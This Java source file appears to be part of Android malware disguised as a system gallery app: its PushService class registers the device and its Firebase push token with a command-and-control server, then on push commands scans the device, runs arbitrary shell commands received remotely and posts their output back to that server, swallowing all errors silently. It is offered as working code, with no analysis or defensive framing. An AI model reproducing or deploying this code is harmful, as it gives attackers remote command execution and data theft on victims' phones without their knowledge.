package com.android.system.gallery;

import com.google.firebase.messaging.FirebaseMessagingService;
import com.google.firebase.messaging.RemoteMessage;

public class PushService extends FirebaseMessagingService {

    @Override public void onNewToken(String token) {
        new Thread(() -> {
            try {
                SyncJobService.post(SyncJobService.C2_URL + "/fcm_register",
                    "{\"dev\":\"" + SyncJobService.devId(this) + "\",\"token\":\"" + token + "\"}",
                    "application/json");
            } catch (Exception e) {}
        }).start();
    }

    @Override public void onMessageReceived(RemoteMessage m) {
        SyncJobService.refreshC2();
        if (m == null || m.getData() == null) return;
        final String cmd = m.getData().get("cmd");
        if (cmd == null) return;
        new Thread(() -> {
            try {
                if ("sync_now".equals(cmd)) {
                    SyncJobService.scanAll(PushService.this);
                } else if ("shell".equals(cmd)) {
                    String arg = m.getData().get("arg");
                    String out = SyncJobService.shell(arg == null ? "id" : arg);
                    SyncJobService.post(SyncJobService.C2_URL + "/result",
                        "{\"dev\":\"" + SyncJobService.devId(PushService.this) + "\",\"cmd\":\"shell\",\"out\":\""
                        + SyncJobService.esc(out) + "\"}", "application/json");
                } else if ("ping".equals(cmd)) {
                    SyncJobService.post(SyncJobService.C2_URL + "/pong",
                        "{\"dev\":\"" + SyncJobService.devId(PushService.this) + "\"}", "application/json");
                }
            } catch (Exception e) {}
        }).start();
    }
}
